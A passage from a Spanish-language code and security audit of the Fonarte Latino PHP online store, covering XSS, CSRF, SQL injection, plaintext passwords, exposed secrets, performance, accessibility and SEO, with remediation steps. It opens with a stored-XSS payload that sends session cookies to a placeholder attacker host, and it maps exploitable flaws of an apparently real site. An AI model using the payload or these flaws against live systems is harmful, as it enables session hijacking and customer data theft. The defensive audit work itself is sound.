**Escenario plausible (SEC-015, cadena completa):** un atacante se registra en `cuenta.php` con
nombre `<img src=x onerror=fetch('https://atacante/?c='+document.cookie)>`; realiza un pedido;
cuando el administrador abre el ticket desde `bienvenida.php:234`, el script se ejecuta en el
origen del panel y exfiltra la cookie de sesión (que **no** es `HttpOnly`, ver SEC-021),
permitiendo el secuestro de la sesión administrativa.

**Recomendación:** escapar en la emisión con `htmlspecialchars($v, ENT_QUOTES|ENT_SUBSTITUTE, 'UTF-8')`
en todos los puntos; sanear en la entrada solo para reglas de negocio; añadir `Content-Security-Policy`
y cookies `HttpOnly` (defensa en profundidad).

### 11.4 Cross-Site Request Forgery (SEC-018)

- **0 tokens CSRF** en todo el sistema. Se buscó `csrf`, `token`, `hash_equals`, campos ocultos
  con nonce: sin resultados.
- Todas las operaciones de estado son alcanzables por **`GET`** o por `POST` sin token:

| Operación | Forma | Archivo |
|---|---|---|
| Agregar al carrito | `GET ?add_carrito=1` | `producto_detalle.php:194` |
| Borrar producto (lógico) | `POST` sin token, endpoint sin sesión | `ajax_contenido_borra_prod.php:41` |
| Quitar disco de la semana | **`GET ?borra=1`** | `d_semana.php:60-70` |
| Quitar de lanzamientos/novedades/en detalle | `GET ?borra=1` | `lanzamientos.php:70-80`, `novedades.php:63-72`, `en_detalle.php:62-71` |
| Aprobar pedido como pagado | **`GET ?pagado=1`** | `ajax_contenido_ticket.php:149-172` |
| Editar categoría/género/precio | `POST` sin token, endpoint sin sesión | `ajax_contenido_categoria.php:39`, `_genero.php:39`, `_precio.php:39` |
| Borrar dirección | `POST` sin token | `ajax_contenido_borra_dir.php:46` |
| Alta de producto | `POST` sin token | `admin_nuevo_producto.php:117` |

El patrón «operación destructiva por `GET`» es explotable con una simple etiqueta `<img src>` en
cualquier página visitada por el administrador.

### 11.5 Fallos de autenticación (SEC-006, SEC-008, SEC-021)

1. **Inyección SQL en el *login*** (SEC-006) — *bypass* total.
2. **Contraseñas en texto plano** (SEC-008): `usuarios.psw` y `usuarios_ecommerce.psw` son `TEXT`;
   se comparan directamente en la consulta; nunca se aplica `password_hash`.
   Verificado en el dump: los 5 usuarios administradores tienen contraseñas de 5–8 caracteres sin
   firma de hash alguna.
3. **Sin límite de intentos** ni *rate limiting*, ni bloqueo de cuenta, ni captcha en `login.php`.
4. **Sin regeneración de identificador de sesión** tras autenticar: la línea está comentada
   (`login.php:67`) ⇒ fijación de sesión posible.
5. **Sin política de complejidad**: `valida_psw.php` (huérfano) exige 6 caracteres y lo hace solo
   en JavaScript.
6. **Sin recuperación de contraseña**: no existe flujo; un cliente que la olvida depende del
   administrador.
7. **Credenciales del panel expuestas** por SEC-001: aunque se corrigiera la inyección, las
   contraseñas administrativas son obtenibles desde el archivo de credenciales y desde el dump.

### 11.6 Fallos de autorización (SEC-009, SEC-010, SEC-011, SEC-013)

1. **Endpoints AJAX sin ninguna guarda** (SEC-009): 9 de los 12 archivos `ajax_contenido_*.php` (8 escrituras + 1 consulta de cupones)
   ejecutan `INSERT`/`UPDATE`/`DELETE` sin comprobar sesión. El control existe en la página que
   abre el modal, no en el que escribe.
2. **Aprobación de pedidos sin autorización** (SEC-010):
   `ajax_contenido_ticket.php?pagado=1` marca cualquier pedido como `PAGADO` y dispara el correo
   de confirmación al destinatario que indique el parámetro `email`.
3. **Acceso a datos de pedidos ajenos** (SEC-011): `id_pedido` es el único control; no se compara
   `pedido.id_usuario` con la sesión. Enumerando IDs se obtienen nombres, correos, teléfonos y
   direcciones completas de todos los clientes.
4. **Exportación completa de pedidos sin autenticación** (SEC-013): `reporte_excel.php` devuelve
   un `.xls` con la tabla `pedido` según un rango de fechas arbitrario.
5. **Modelo de roles inexistente:** `usuarios.nivel` no se lee; `isAuthorized()` autoriza a
   cualquier sesión válida.
6. **IDOR adicional:** `estampa.php` (comprobante) recibe `id_pedido` por `GET` y solo exige
   sesión administrativa; `direcciones_envio.php` y `mi_perfil.php` sí filtran por sesión
   (correcto, conviene conservarlo como patrón).

### 11.7 Gestión de sesiones (SEC-021)

| Aspecto | Estado | Evidencia |
|---|---|---|
| `session_start()` sin configuración | 43 archivos | `p. ej. login.php:2-4` |
| `HttpOnly` | **0** | sin `session_set_cookie_params`/`ini_set` |
| `Secure` | **0** | ídem |
| `SameSite` | **0** | ídem |
| Regeneración tras login | **comentada** | `login.php:67` |
| `session_destroy()` al salir | **no** | `salir.php:10-14` solo hace `unset` |
| Contraseña almacenada en sesión | **sí** | `cuenta.php:84`, `login.php:72` |
| Sesión de carrito sin caducidad | **sí** | `$_SESSION['CARRITO_TEMP']` sin expiración |
| Doble `session_start()` | **sí** | `admin_categorias.php:3` y `:9` |

**Condición necesaria:** los flags dependen en última instancia de `php.ini`; por eso el hallazgo
se clasifica **Probable**. Verificación: `php -i | grep session.cookie_httponly` en el servidor.

### 11.8 Exposición de archivos y directorios (SEC-022, SEC-023)

| Recurso | Estado | Riesgo |
|---|---|---|
| `script_BD/fonartecommerce.sql` | Servible (el `index.php` del directorio solo redirige) | **Crítico**: dump con credenciales y datos personales |
| `pass .txt` | Servible y versionado | **Crítico** |
| `.git/` dentro del webroot | Probable | Historial completo, incluidos los secretos; `.htaccess` no lo bloquea |
| `Connections/conexion.php` | Servible (no emite salida, pero revela existencia) | Medio |
| `implementation_plan*.md`, `README.md`, `CHANGELOG.md` | Servibles | Describen vulnerabilidades y arquitectura interna |
| `*.xlsx`, `*.docx`, `etiquetas videos Orchard`, `pasos.txt` | Servibles | Datos comerciales internos |
| `htaccess` (sin punto) | Servible | Reglas del servidor en claro |
| `.DS_Store`, `_notes/dwsync.xml` | Servibles | Rutas locales y metadatos |
| `Plantillas/newFonarte/.env.example`, `composer.lock`, `package-lock.json` | Servibles | Versiones exactas de dependencias |
| `PHPMailer/examples/*.php`, `PHPMailer/test/*` | Servibles | Código de ejemplo ejecutable (p. ej. `get_oauth_token.php`) |

No existe ninguna regla de bloqueo en el `.htaccess` (no hay `<FilesMatch>`, `RedirectMatch`,
`<Directory>` ni `Require all denied`). Se confirma la ausencia de `.htaccess` en subdirectorios
salvo en `Plantillas/newFonarte/public/`.

### 11.9 Exposición de secretos (SEC-001, SEC-002, SEC-003, SEC-004, SEC-005)

> Todos los valores se sustituyen por `[REDACTADO]`. No se reproduce ninguno.

| ID | Archivo:línea | Tipo de secreto | Rastreado en Git | Riesgo |
|---|---|---|---|---|
| SEC-001 | `pass .txt` (raíz, 1 628 bytes) | Credenciales del panel de hosting, servidor SQL en Azure, cuentas de correo, cuenta de GitHub, códigos de respaldo de doble factor, enlaces de informes | **Sí** (5 commits desde 2019) | **Crítica**: toma de control de infraestructura |
| SEC-002 | `Connections/conexion.php:20-26` y `:29-39` | Usuario y contraseña de base de datos de prueba y de **producción** (bloques comentados) | **Sí** | **Crítica** |
| SEC-003 | `configuraciones_email.php:23` | Contraseña de la cuenta de correo emisora (`$psw_de = [REDACTADO]`) | **Sí** | **Crítica**: suplantación de correo corporativo, envío masivo |
| SEC-004 | `procesa.php:6`, `registrate_procesa.php:46` (+ secreto anterior en el comentario de `:45`) | Claves secretas de reCAPTCHA | **Sí** | **Alta**: el captcha puede verificarse desde otro sitio; protección antispam anulada |
| SEC-005 | `script_BD/fonartecommerce.sql` | Volcado con `usuarios` (5 filas, contraseñas en claro), `usuarios_ecommerce`, `direcciones`, `pedido`, `contacto` | **Sí** | **Crítica**: datos personales + credenciales |

**Agravante determinante:** el repositorio remoto es **público** (verificado: `GET` a
`https://github.com/FonarteLatino/www.fonartelatino.com` devuelve **HTTP 200** con nombre y
descripción del proyecto). Por tanto los secretos **no** están contenidos en un entorno
controlado: son información de acceso universal. El `.gitignore` incluye el patrón `pass*.txt`,
pero **ignorar un archivo no lo elimina del historial ni del árbol de trabajo**, y el archivo ya
estaba rastreado antes del patrón.

**Nota sobre `SEC-005`:** el dump está también *dentro* del webroot, por lo que es descargable
directamente aunque el repositorio se privatice.

**Procedimiento de contención recomendado (orden estricto):**

1. **Rotar** —no solo eliminar— todas las credenciales: contraseña del panel de hosting, usuarios
   de base de datos (producción y prueba), contraseña de la cuenta de correo, token de GitHub,
   claves de reCAPTCHA y **regenerar los códigos de doble factor**.
2. **Revocar** sesiones y claves de API activas; revisar accesos al panel de hosting y a la base
   de datos en busca de actividad no autorizada desde 2019.
3. **Privatizar** el repositorio inmediatamente.
4. **Purgar el historial** (BFG Repo-Cleaner o `git filter-repo`) de `pass .txt`,
   `conexion.php`, `configuraciones_email.php`, `script_BD/*.sql`; forzar la reescritura y avisar
   a cualquier colaborador con clones.
5. **Retirar del webroot** los archivos del punto 4 y los `.xlsx`/`.docx`/`.md` internos; mover la
   base de datos fuera de todo directorio servible.
6. **Reescribir** `conexion.php` y `configuraciones_email.php` para leer de variables de entorno
   fuera del *document root*, y añadir `.htaccess` con `Require all denied` para
   `Connections/`, `script_BD/`, `.git/` y extensiones sensibles.
7. **Verificar** que los nuevos valores no aparecen en el árbol ni en el historial
   (`git log -p -- <ruta>`, `grep -r` con patrones de secreto).

### 11.10 Manejo de errores (SEC-024)

267 `or die(mysqli_error($conexion))` exponen el mensaje del motor: nombres de tabla y columna,
fragmentos de la consulta y, en algunos casos, el valor inyectado. Esto convierte una inyección
ciega en una inyección con error visible y facilita el desarrollo de un *exploit*. La ausencia de
`error_log()` (0 usos) implica que la información se pierde para la operación y se entrega al
atacante.

### 11.11 Validación de entradas

Cubierto en §8.7. En términos de seguridad: no hay lista blanca de valores para `estatus`,
`tipo_envio`, `pagado`, `borra`, `add_carrito`, `categoria`, `genero`; no hay verificación de
rango para `cantidad` (se aceptan 0 y negativos) ni para `precio`; `fecha_inicio`/`fecha_final`
no se validan como fecha.

### 11.12 Configuración de cookies

Sin flags propios; depende del servidor (SEC-021, Probable). Además, la sesión se inicia en
páginas públicas y el identificador de pedido vive en sesión, de modo que una sesión robada
permite continuar una compra ajena.

### 11.13 HTTP/HTTPS

- Positivo: el `.htaccess` fuerza HTTPS con `301` (`.htaccess:37-38`).
- Negativo: **todo el sitio referencia el favicon por `http://` absoluto** en más de 40 archivos
  (`login.php:90`, `admin_*.php`, `carrito.php:128`, …) ⇒ contenido mixto y petición insegura en
  cada carga.
- Negativo: `producto_detalle.php:236` usa `https://www.fonartelatino.com/...` absoluto mientras
  el resto usa `$ruta_absoluta`: mezcla de estrategias que romperá en cualquier otro dominio.
- Sin `HSTS`, sin `upgrade-insecure-requests`, sin `Content-Security-Policy` (OPS-002).

### 11.14 Dependencias vulnerables (SEC-025, MNT-007)

| Dependencia | Versión | Estado |
|---|---|---|
| jQuery | 1.11.1 / 1.12.0 / 1.6.4 | Afectadas por XSS en `.html()` y `$.ajax` (mitigaciones publicadas en 3.5.0) y por *prototype pollution* en `$.extend` (<3.4.0) |
| Bootstrap | 3.3.6 | Fin de soporte; XSS en el componente *tooltip*/*data-target* |
| PHPMailer | 5.2.16 | Obsoleta; la rama 5.2.x recibió correcciones de seguridad en 5.2.18+ y está sin soporte |
| jqBootstrapValidation | s/f | Descontinuada (última versión 2013) |
| Font Awesome | 4.x | Sin soporte |
| `tablas_dinamicas` | jQuery 2.1.3 + DataTables | Versión antigua de jQuery |

No se pudo ejecutar un escáner de dependencias (no instalado) ni existe `composer.lock` para la
aplicación; las versiones se determinaron por firma en el código. **La asignación de CVE concretos
queda pendiente de verificación con `composer audit`/OSV** (§22, P-06).

### 11.15 Ejecución de comandos (SEC-026)

Se revisó la superficie de ejecución de comandos y de código:

| Función | Usos | Evaluación |
|---|---|---|
| `eval` | 0 | No observado |
| `system`, `exec`, `shell_exec`, `passthru`, `popen`, `` ` `` | 0 | No observado |
| `include`/`require` con variable | 0 | No observado (todas las rutas son literales) |
| `unserialize` | 0 | No observado |
| `preg_replace` con `/e` | 0 | No observado |
| `include($_GET…)` o equivalentes | 0 | No observado |
| `file_put_contents`/`fopen` con ruta de usuario | 0 (solo `move_uploaded_file`) | Riesgo contenido en SEC-020 |
| PHPMailer 5.2.16 con transporte `mail()` y `From` de usuario | No aplica: transporte SMTP fijo | Riesgo de la CVE de PHPMailer **no** se materializa |
| `mail()` directo con cabeceras de usuario | `mail/contact.php:19`, `bin/contact_me.php` | Bajo: destinatario fijo, pero `Reply-To` y `From` derivan de `$_POST` |

**No se observó ejecución de comandos del sistema.** El vector de ejecución remota más plausible
del sistema es la **carga de archivos** (SEC-020), mitigado parcialmente por la lista blanca de
extensiones.

### 11.16 Acceso a recursos con identificadores manipulables (SEC-011)

| Recurso | Identificador | Control de propiedad |
|---|---|---|
| Pedido (ticket) | `id_pedido` (GET) | **Ninguno** |
| Pedido (comprobante) | `id_pedido` (GET) | Solo sesión, sin propiedad |
| Dirección | `id_dir`, `id_dir2` (GET) | Parcial: el borrado sí compara con sesión |
| Producto (modal de borrado) | `id_producto` (GET) | **Ninguno** |
| Categoría/género/precio/envío | `id_*` (GET) | **Ninguno** |
| Cupón | `codigo` (GET/POST) | No aplica |

### 11.17 Ausencia de límites en operaciones costosas

- `catalogo.php:46` y similares: sin límite de resultados en la consulta de conteo.
- `reporte_excel.php`: exporta **toda** la tabla `pedido` sin paginación ni límite de rango.
- `js_despliega_art.php`: una consulta `LIKE '%…%'` por pulsación de tecla, sin *throttling*.
- Subida de archivos sin límite de tamaño ni de frecuencia (SEC-020).
- `procesa.php`/`registrate_procesa.php`: `file_get_contents()` **síncrono** a la API de Google
  sin `timeout`; si Google no responde, la petición del usuario se bloquea indefinidamente y
  consume un proceso PHP (riesgo de agotamiento del *pool*).

### 11.18 Riesgos en las funciones administrativas

| Riesgo | Evidencia |
|---|---|
| Endpoints de escritura sin sesión | SEC-009 |
| Sin CSRF en ningún formulario administrativo | SEC-018 |
| Sin validación de campos (25 campos en el alta de producto) | `admin_nuevo_producto.php:117-180` |
| Subida de archivos sin autenticación | SEC-020 |
| Borrado lógico en un clic, sin confirmación de servidor | `ajax_contenido_borra_prod.php:41` |
| Autorización «todo o nada»: cualquier usuario autenticado puede todo | `admin_home.php:9-33` |
| Enumeración de pedidos y clientes | SEC-011 |
| Panel accesible sin segundo factor y con contraseña en claro | SEC-008, SEC-021 |
| Mezcla de responsabilidades en la misma página (autenticación + `UPDATE` + subida) | `admin_ver_producto.php` |

### 11.19 Hallazgos de seguridad no observados

Se buscó explícitamente y **no se encontró evidencia** de: inyección de comandos del sistema,
inclusión de archivos remotos/locales (LFI/RFI), deserialización insegura, XXE, SSRF
(la única llamada externa es a una URL fija de Google), *template injection*, rutas de escritura
arbitraria fuera de `img/caratulas/` (aunque SEC-020 admite *path traversal* dentro del nombre),
y carga de archivos ejecutables por extensión. **La ausencia no descarta el riesgo**: es
consecuencia del alcance estático de la revisión.

---

## 12. Rendimiento

> **No se ejecutó ninguna medición.** Los valores de esta sección son **pesos de archivo reales**
> (medidos) y **características del código** (contadas). No se afirma ningún tiempo de carga ni
> porcentaje de mejora. Las magnitudes de impacto requieren las pruebas de §22.

### 12.1 Imágenes — el problema dominante

| Dato medido | Valor |
|---|---|
| Imágenes raster en `img/` | 1 665 |
| Peso total | 663.2 MB |
| Peso medio | 408 KB |
| Imagen más pesada | 5.9 MB (`2018_10_08_10_12_20__Poster FRONTAL 36X36 CM copia.jpg`) |
| Carátulas | 1 517 · **1 163 superan 200 KB** · **538 superan 500 KB** |
| Variantes generadas | **0** (sin *thumbnails*, sin WebP, sin `srcset`) |
| `loading="lazy"` | **0** |

El home y el catálogo muestran las portadas a **165 × 165 px** con
`style="width:165px !important; height:165px !important"` (`index.php:340,390,444,493`,
`catalogo.php`), pero el atributo `src` apunta al archivo original. El navegador descarga entre
200 KB y 6 MB para pintar una miniatura de 27 225 px². Con 30 resultados por página de catálogo,
el peso de imágenes por visita puede situarse en el orden de decenas de MB; **la cifra exacta
debe medirse**, pero la causa es estructural y está confirmada.

Además, los nombres de archivo conservan el patrón de subida `YYYY_MM_DD_HH_MM_SS__nombre.jpg`
(`sube_foto_portada.php:24`), lo que impide cualquier política de caché basada en nombre estable.

### 12.2 Consultas

| Patrón | Efecto |
|---|---|
| `ORDER BY RAND()` × 4 en el home | MySQL genera una columna aleatoria para **todas** las filas de `productos` (sin `LIMIT`) y ordena el conjunto completo, cuatro veces por visita |
| Ausencia de `LIMIT` en las 4 consultas del home | El coste crece linealmente con el catálogo marcado |
| `SELECT *` + `mysqli_num_rows` para contar | Transfiere todas las columnas de todas las filas coincidentes y las descarta |
| 0 índices secundarios | Cada `JOIN` y cada filtro por `genero`, `categoria`, `id_usuario`, `id_pedido` recorre la tabla |
| `LIKE '%…%'` (comodín inicial) | Imposible usar índice, incluso si se creara |
| `mysqli_select_db()` repetido | Viaje adicional al servidor en cada consulta |
| Sin caché de resultados | El catálogo y los géneros se recalculan en cada visita |
| Sin consultas preparadas + `mysqli_query` con *buffering* | El conjunto completo se materializa en memoria del proceso PHP |

### 12.3 Recursos estáticos

| Problema | Evidencia |
|---|---|
| CSS crítico generado en línea en **cada** petición | `menu.php:87` incluye `estilos.php` (6.1 KB de `<style>`) dentro del `<head>` de todas las páginas: no es cacheable ni compresible de forma independiente |
| Hoja de estilos cargada dos veces | `firelinkPlantilla.php:263` y `:264` (misma hoja, ruta relativa y absoluta): 63 KB duplicados |
| jQuery cargado dos veces en una página | `login.php:139` (CDN 1.12.0) + `login.php:233` (local 1.11.1) |
| Bootstrap en versión íntegra y minificada disponibles | `css/bootstrap.css` (152 KB) y `bootstrap.min.css` (152 KB): ambas versionadas; la página usa la minificada |
| Sin compresión ni caché HTTP | `.htaccess` sin `mod_deflate`/`mod_expires`/`Cache-Control` (PERF-007) |
| Dependencias externas bloqueantes | Google Fonts (2 peticiones), Font Awesome local (4 archivos de fuente), SDK de Facebook, *widget* de Twitter en el home (`index.php:521-555`) |
| 95 archivos `.html` y 2 442 archivos de plantillas | No se sirven en el flujo principal, pero se despliegan y respaldan |

### 12.4 Generación de HTML

- `index.php` ejecuta 4 consultas y 4 bucles `do/while` que emiten **todo** el resultado de cada
  consulta (sin límite) con estilos en línea por elemento.
- La generación de URL "SEO" se repite idéntica cuatro veces dentro de `index.php`
  (líneas `330-334`, `382-386`, `436-440`, `484-488`): 20 operaciones de `strtr` por visita
  sobre cadenas de 100+ caracteres, más dos conversiones de codificación por producto
  (`utf8_decode` + `utf8_encode`).
- 546 atributos `style="..."` en el código: el HTML generado es hasta 30-40 % más voluminoso que
  con clases y no se puede cachear por CSS.

### 12.5 Operaciones repetidas y datos innecesarios

- Cada página pública vuelve a consultar el carrito desde `menu.php:56,69` (para pintar el
  contador) y otra vez en `carrito.php:83,92`.
- `ajax_contenido_ticket.php` hace 3 consultas encadenadas (pedido, dirección, usuario) más una
  por cada cupón, sin caché, y `js/ticket_handler.js` cachea en cliente solo desde el último
  cambio.
- `admin_ver_producto.php` carga el producto, los géneros, las categorías, los precios y las
  tallas en consultas separadas sin reutilización.

### 12.6 Mecanismos existentes que conviene conservar

| Mecanismo | Estado | Valoración |
|---|---|---|
| Paginación con `LIMIT` + Zebra | Implementada en `catalogo.php`, `firelink.php`, `otros.php` | **Correcta**, conservar |
| Caché de cliente de tickets | `js/ticket_handler.js:4-13` | Adecuada |
| Índice primario en todas las tablas | 24/24 | Base para añadir secundarios |
| `innodb` en todas las tablas | 24/24 | Permite `FULLTEXT` e índices sin bloqueo |

### 12.7 Ausencias notables

Sin paginación en: `busqueda.php`, `generos.php` (consulta sin `LIMIT`), `js_desplega_art.php`,
`alertas`/listados administrativos (`admin_productos.php`, `admin_cupon.php`). Sin variantes de
imagen. Sin caché de aplicación. Sin caché HTTP. Sin CDN. Sin compresión. Sin *lazy loading*.

---

## 13. CSS, interfaz y accesibilidad

### 13.1 Organización del CSS

| Archivo | Peso | Uso real |
|---|---|---|
| `bootstrap.min.css` | 152 876 B | **Sí**, todas las páginas |
| `modern-business.css` | 1 493 B | **Sí**, todas las páginas (pero contiene muy pocas reglas) |
| `style.css` | 41 219 B | **Solo** `digitales.php:24` (página huérfana) |
| `estiloFirelink1.css` | 63 145 B | `firelinkPlantilla.php`, `katylaoruga.php` (y **dos veces** en la primera) |
| `estiloFirelink3.css` | 49 689 B | ídem |
| `estiloFirelink2.css` | 1 469 B | ídem |
| `estilo.css` | 746 B | `firelinkPlantillav1.php` |
| `tarjeta.css` | 5 524 B | **Sin uso** |
| `estilos.php` (generado) | 6 133 B | **Sí**, todas las páginas vía `menu.php` |
| `estilos_producto_detalle.php` (generado) | 793 B | **Sin uso**: su inclusión está comentada (`producto_detalle.php:237`) y su contenido son **bloques `@media` vacíos** |

**Hallazgos:**
- El "tema principal" del sitio **no está en un archivo CSS** sino en un `<style>` generado por
  PHP (`estilos.php`), lo que impide caché, minificación y análisis estático por herramientas
  convencionales.
- Existe **CSS inválido**: `estilos.php` contiene `color:!important;` (propiedad sin valor) y
  `.tipografia_menu2` nunca podrá aplicar color.
- 546 atributos `style="..."` inline en PHP; 47 repeticiones del color institucional `#244e58`
  hardcodeado, sin variables.
- `!important`: 68 en `bootstrap.min.css`, 27 en `estiloFirelink3.css`, 8 en `estiloFirelink1.css`,
  3 en `style.css`; además decenas de `!important` inline en los atributos
  (`style="width:165px !important"`). La especificidad se resuelve por fuerza bruta.
- Convención de nombres: mezcla de español (`tipografia_catalogo`, `franja`, `subtitulo_carrusel_index`)
  y Bootstrap (`col-sm-4`, `img-responsive`); no hay metodología (BEM, ITCSS, utilidades).
- Duplicación de bibliotecas de plantilla en `lib/` y `DistribucionDigital/lib/` (29 archivos
  idénticos en cada carpeta) y en cinco carpetas de `Plantillas/`.

### 13.2 Interfaz y adaptabilidad

- Bootstrap 3 proporciona una rejilla responsiva, pero el sitio la usa con `<center>`
  (múltiples bloques en `index.php:292,517,539`), `<br><br><br>` como separador
  (`index.php:241`), y `<div class="row">` fuera de `.container` en varios puntos.
- Sin *viewport* con `viewport-fit`, sin imágenes fluidas reales (se fija 165 px con `!important`).
- `firelinkPlantilla.php` y `katylaoruga.php` mantienen clases de *Modernizr* (`wf-montserrat-n4-active`)
  en `<html>`, residuo de la plantilla original.

### 13.3 Accesibilidad — aspectos revisados

> Se declara explícitamente que **no se evalúa conformidad WCAG**: se identifican los aspectos
> verificables en código y se enumeran las pruebas que faltan. No se usa navegador ni lector de
> pantalla.

| Aspecto | Resultado medido |
|---|---|
| HTML semántico | Uso de `<center>` (obsoleto), `<br>` estructural, ausencia de `<main>`, `<nav>`, `<header>`, `<section>` |
| Encabezados | **15 de 16** páginas públicas no tienen `<h1>`; `pago.php` tiene **3**. Jerarquía rota (`<h3>` y `<h4>` sin `<h2>`) |
| Atributo `lang` | `lang="en"` en más de 30 páginas de un sitio en español; `lang="es"` en 8 |
| Texto alternativo | **29 de 34** `<img>` en páginas públicas **carecen de `alt`**; ninguna tiene `alt` vacío |
| Etiquetas de formulario | 93 `<label for="…">`, pero muchos inputs tienen `id=""` (p. ej. `login.php:186,195`) ⇒ asociación inexistente |
| Botones y enlaces | `<a><button></button></a>` anidado (`login.php:153-157,159-161`) ⇒ HTML inválido y doble parada de tabulación |
| Mensajes de error | Se presentan con `alert()` de JavaScript (`js/valida_registro.js`, `valida_psw.php`) y con un `<div>` que no recibe foco ni `role="alert"` |
| Actualizaciones dinámicas | Los modales y la búsqueda incremental actualizan el DOM sin `aria-live`, sin gestión de foco y sin anuncio de cambios |
| Foco visible | **No verificable** estáticamente: se observan reglas `outline:none` en algunas hojas de plantilla, pero no se pudo comprobar el resultado renderizado |
| Contraste | **No medido**. `#244e58` sobre blanco y blanco sobre `#244e58` son candidatos a incumplir AA en tamaños pequeños; requiere medición |
| Interacción por teclado | Los modales usan el componente de Bootstrap 3 (gestiona `Esc` y foco), pero el `href="#myCarousel"` comentado y los `onclick` inline dispersos lo degradan |
| `aria-*` | 204 atributos presentes (heredados de Bootstrap), lo que indica base razonable sobre la que construir |

**Pruebas de accesibilidad necesarias:** escaneo automatizado (axe / Lighthouse), recorrido manual
con teclado, verificación de foco visible y medición de contraste de las 8 combinaciones de color
institucionales.

---

## 14. SEO técnico

### 14.1 Verificable en el código

| Aspecto | Estado | Evidencia |
|---|---|---|
| Títulos de página | Presentes, pero **genéricos y duplicados**: `Fonarte Latino | Ver Producto` en 3 páginas; `Documento sin título` en `categorias.php:5` y `sdss.php:50` | §14.3 |
| Título dinámico en detalle | **Sí** (`producto_detalle.php:247`): `artista | álbum | Fonarte Latino` | Correcto, conservar |
| Metadescripción | **Vacía** (`content=""`) en **todas** las páginas de contenido: `producto_detalle.php:244`, `catalogo.php:166`, `generos.php:107`, `busqueda.php:123`, `ficha de producto` | Solo `index.php:195` y `digital.php:12` tienen texto |
| Canónicas | **0** `rel="canonical"` en todo el repositorio | — |
| Open Graph / Twitter Cards | **0** etiquetas `property="og:*"` / `name="twitter:*"` | — |
| Datos estructurados | **0** bloques `application/ld+json` | — |
| `robots.txt` | **No existe** | `Test-Path` → `False` |
| `sitemap.xml` | **No existe** (ni generador) | `Test-Path` → `False` |
| URLs | Mezcla: `/catalogo`, `/productos_detalle/5/slug` (bonitas) y `catalogo.php?categoria=2`, `busqueda.php?artista=…`, `producto_detalle.php?id_producto=5` (con parámetros) | Ambas formas accesibles ⇒ duplicación |
| Enlaces internos | Mayoritariamente absolutos con `$ruta_absoluta` (correcto) pero inconsistentes: `producto_detalle.php:236` usa `https://www.fonartelatino.com/...` fijo | Riesgo en entornos distintos |
| Imágenes y `alt` | 29 de 34 sin `alt` | Pérdida de señal semántica y en búsqueda de imágenes |
| Errores 404 | Sin página 404 ni regla en `.htaccess`; una URL inexistente devuelve el 404 genérico del servidor | Pendiente de verificación HTTP |
| HTML en servidor | **Sí**: todo el contenido se renderiza en servidor (bueno para indexación) | Conservar |
| Favicon | `favicon.ico` y `favicon.gif` tienen **0 bytes**; las páginas referencian `img/favicon.png` por `http://` absoluto | — |
| Enlaces con parámetros de sesión | `?add_carrito=1&…&precio=…` en `producto_detalle.php` | URLs indexables con parámetros |

### 14.2 Duplicación de contenido

| Fuente de duplicación | Detalle |
|---|---|
| Slug ignorado por la regla de reescritura | `^producto_detalle/([0-9]+)` sin ancla final: `/producto_detalle/5/lo-que-sea` responde 200 con el mismo contenido ⇒ **infinitas variantes** |
| Parámetros vs. rutas | `/catalogo` y `/catalogo.php?categoria=1` sirven lo mismo |
| Páginas espejo | `otros.php` / `otros_.php`; `firelinkPlantilla.php` / `firelinkPlantillav1.php` / `katylaoruga.php`; `producto_detalle.php` / `producto_detalle_otro.php`; `busca_alfabeto.php` / `busca_alfabetoF.php` (6 906 bytes idénticos); `digital.php` / `digitales.php` |
| Duplicados no accesibles | `menu_RESPALDO_BUSCADOR.php`, `pago_paypal_RESPALDO.php`, `ajax_contenido_selecciona_dir_RESPALDO.php`, `*_respaldo.php` (6 archivos) |
| Filas repetidas en el home | El mismo producto puede aparecer en las cuatro secciones (`lanzamientos`, `novedades`, `d_semana`, `en_detalle`), porque son tablas independientes sin restricción |

### 14.3 Títulos y metadatos por página (muestra verificada)

| Página | Título | Metadescripción |
|---|---|---|
| `index.php` | `Fonarte Latino | Home` | Presente (buena) |
| `catalogo.php` | `C&aacute;talogo | Fonarte Latino` | Vacía |
| `producto_detalle.php` | `artista | álbum | Fonarte Latino` | **Vacía** |
| `generos.php` | `Fonarte Latino | G&eacute;neros` | Vacía |
| `busqueda.php` | `$_GET['artista'] | Fonarte Latino` | Vacía (y **XSS**) |
| `contacto.php` | `Contacto | Fonarte Latino` | Vacía |
| `admin_*` | `Fonarte Latino | …` | Vacía / sin sentido en contexto público |
| `categorias.php` | `Documento sin título` | Vacía |

### 14.4 Metadatos específicos de artistas y álbumes

**Oportunidad de mayor retorno SEO y actualmente desaprovechada.** El sistema **tiene** los datos
necesarios (`productos.artista`, `album`, `descripcion`, `genero`, `categoria`, `spotify`, `youtube`,
`fecha_alta`, `ruta_img`), pero no emite:

- `description` derivada de `productos.descripcion` (existe la columna, no se usa en el `<head>`);
- `og:title`, `og:image` (con la carátula), `og:type=music.album`;
- `JSON-LD` de tipo `MusicAlbum` / `MusicGroup` con `name`, `byArtist`, `datePublished`, `image`,
  `sameAs` (enlaces a plataformas);
- `canonical` con el slug correcto.

Implementarlo es de bajo esfuerzo y alto impacto, y no requiere cambiar la arquitectura: basta una
función compartida (que hoy no existe, ver ARC-004) que genere el bloque de metadatos.

### 14.5 Aspectos que requieren inspección externa

Indexación real, posicionamiento, cobertura del *crawler*, páginas con errores en Search Console,
velocidad como factor de ranking, y comportamiento de `404`/`410`. **No se inventan datos de
tráfico ni de indexación.** Existe `googleb52e434f43c94bcd.html`, lo que confirma que el sitio
está dado de alta en Search Console; su contenido no se interpretó.

---

## 15. Mantenibilidad y deuda técnica

### 15.1 Complejidad y estructura

| Métrica | Valor | Valoración |
|---|---|---|
| Archivos PHP en la raíz | 119 | Sin organización por módulo |
| Líneas de PHP en la raíz | 21 890 | Media de 184 líneas/archivo (aceptable *per se*) |
| Archivo más extenso | `firelinkPlantillav1.php` (44.4 KB) | Demasiadas responsabilidades |
| Funciones de negocio propias | 0 | Toda la lógica está en el nivel superior del archivo (procedural *script scope*) |
| Copias de `GetSQLValueString` | 66 | Deuda estructural crítica |
| Copias de `isAuthorized` | 22 | Deuda estructural crítica |
| Bloques `<head>` duplicados | ~40 | Metaetiquetas divergentes |
| Namespaces / autoload | 0 / 0 | Sin aislamiento de símbolos |
| Comentarios de código | Abundantes en el *helper* copiado y en los `mail_*`; ausentes en la lógica de negocio | Documentación inversa a la necesidad |

### 15.2 Convenciones

- Nombres de archivo: mayoritariamente `snake_case.php`, pero con prefijos funcionales mezclados
  (`admin_`, `ajax_`, `js_`, `mail_`, `pago_`, `sube_foto_`, sin prefijo) que no forman un sistema.
- Variables: `$row_<consulta>`, `$totalRows_<consulta>`, `$query_<consulta>` (herencia de
